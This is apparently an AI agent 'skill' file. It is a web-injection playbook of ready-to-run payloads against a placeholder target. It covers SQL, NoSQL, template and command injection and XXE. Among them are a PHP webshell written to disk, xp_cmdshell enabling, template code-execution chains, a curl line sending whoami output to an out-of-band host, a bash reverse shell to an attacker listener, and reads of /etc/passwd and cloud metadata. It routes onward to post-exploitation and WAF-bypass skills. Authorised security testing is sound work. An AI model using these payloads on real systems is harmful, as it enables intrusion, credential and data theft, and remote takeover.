---
name: web-injection
description: Injection testing — SQL injection, NoSQL injection, SSTI, command injection, XXE, LDAP injection. Load when testing parameter inputs that could reach a backend query or template engine.
---
# SKILL: web-injection
SCOPE: SQL injection → NoSQL injection → SSTI → command injection → XXE → LDAP injection.
Load when testing parameter inputs that could reach a backend query or template engine.

---
## PHASE 0 — INJECTION SURFACE DETECTION

  Fuzz all parameters with a single detection payload set:
    ' " ` ; -- //) {{7*7}} ${7*7} #{7*7} | id ; id ; id` ; id `
  
  Automated discovery:
    # SQLi: sqlmap with minimal requests first
    sqlmap -u "https://{{TARGET}}/page?id=1" --level=1 --risk=1 --batch \
      --delay=1 --timeout=10 -p id
    
    # SSTI: use Burp Intruder or manual with math expressions
    {{7*7}}  ${7*7}  #{7*7}  <% 7*7 %>  @{7*7}  *{7*7}

---
## § SQL INJECTION

### Detection (Error-based first)
  ' → database error? YES = likely SQLi
  ' OR '1'='1 → different response? YES = likely SQLi
  ' AND '1'='2 → same as original? YES = confirming

### Extraction (pick method based on response)
  # Error-based (MySQL):
  ' AND extractvalue(1,concat(0x7e,(SELECT version()))) -- -
  
  # Union-based (find column count first):
  ' ORDER BY 1-- -   (increment until error → column count found)
  ' UNION SELECT NULL,NULL,NULL-- -
  ' UNION SELECT table_name,NULL,NULL FROM information_schema.tables-- -
  
  # Blind time-based (MySQL):
  ' AND SLEEP(5)-- -         # 5-second delay = SQLi
  # MSSQL: '; WAITFOR DELAY '0:0:5'--
  # PostgreSQL: '; SELECT pg_sleep(5)--
  # Oracle: ' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--
  
  # Automated with sqlmap after manual confirmation:
  sqlmap -u "https://{{TARGET}}/page?id=1*" --dbs --batch --delay=1
  sqlmap -u "https://{{TARGET}}/page?id=1" -D {{DB}} --tables --batch

### RCE via SQL (if DBA privilege):
  # MySQL FILE privilege:
  ' UNION SELECT "<?php system($_GET['c']); ?>",NULL INTO OUTFILE '/var/www/html/shell.php'-- -
  # MSSQL xp_cmdshell:
  '; EXEC xp_cmdshell('whoami')--
  '; EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE--

---
## § NoSQL INJECTION (MongoDB)

### Auth Bypass
  # POST /login with JSON:
  {"username": {"$ne": null}, "password": {"$ne": null}}
  # URL-encoded:
  username[$ne]=invalid&password[$ne]=invalid

### Data Extraction (blind, char-by-char)
  # Check if first char of password is 'a':
  {"username": "admin", "password": {"$regex": "^a"}}
  # Automate with timing or response length difference

### $where JavaScript injection (if enabled)
  {"$where": "sleep(5000)"}   # Time-delay blind
  {"$where": "function(){return this.username=='admin'}"}

---
## § SERVER-SIDE TEMPLATE INJECTION (SSTI)

### Detection + Engine Fingerprinting
  {{7*7}}     → 49 = Jinja2 (Python), Twig (PHP)
  ${7*7}      → 49 = Freemarker (Java), Thymeleaf, EL
  #{7*7}      → 49 = Groovy, Ruby ERB (sometimes)
  {{7*'7'}}   → 7777777 = Jinja2 | 49 = Twig (distinguishes them)

### Jinja2 RCE (Flask/Django):
  {{config.__class__.__init__.__globals__['os'].popen('id').read()}}
  # Or safer chain:
  {{''.__class__.__mro__[1].__subclasses__()[{{INDEX}}].__init__.__globals__['__builtins__']['__import__']('os').popen('id').read()}}

### Twig RCE (Symfony PHP):
  {{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}

### Freemarker RCE (Java):
  <#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}

---
## § COMMAND INJECTION

  Detection (try each operator):
    param=value; id
    param=value | id
    param=value & id
    param=value && id
    param=value `id`
    param=value $(id)
    param=value%0aid    (newline)

  Blind OOB confirmation:
    param=value; curl http://oob.{{COLLAB}}/?x=$(whoami|base64)

  Full RCE:
    param=value; bash -c 'bash -i >& /dev/tcp/{{LHOST}}/{{LPORT}} 0>&1'

---
## § XXE (XML External Entity)

### Basic File Read
  <?xml version="1.0"?>
  <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
  <root>&xxe;</root>

### Blind OOB (when output not reflected)
  <!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://oob.{{COLLAB}}/?x=%file;">
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  ]>

### SSRF via XXE
  <!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>

---
## ROUTING
  SSRF found         → web-ssrf/SKILL.md
  Auth bypass needed → auth-session/SKILL.md
  RCE achieved       → post-exploitation/SKILL.md
  WAF blocking       → bypass-evasion/SKILL.md
  Finding confirmed  → finding-qualification/SKILL.md
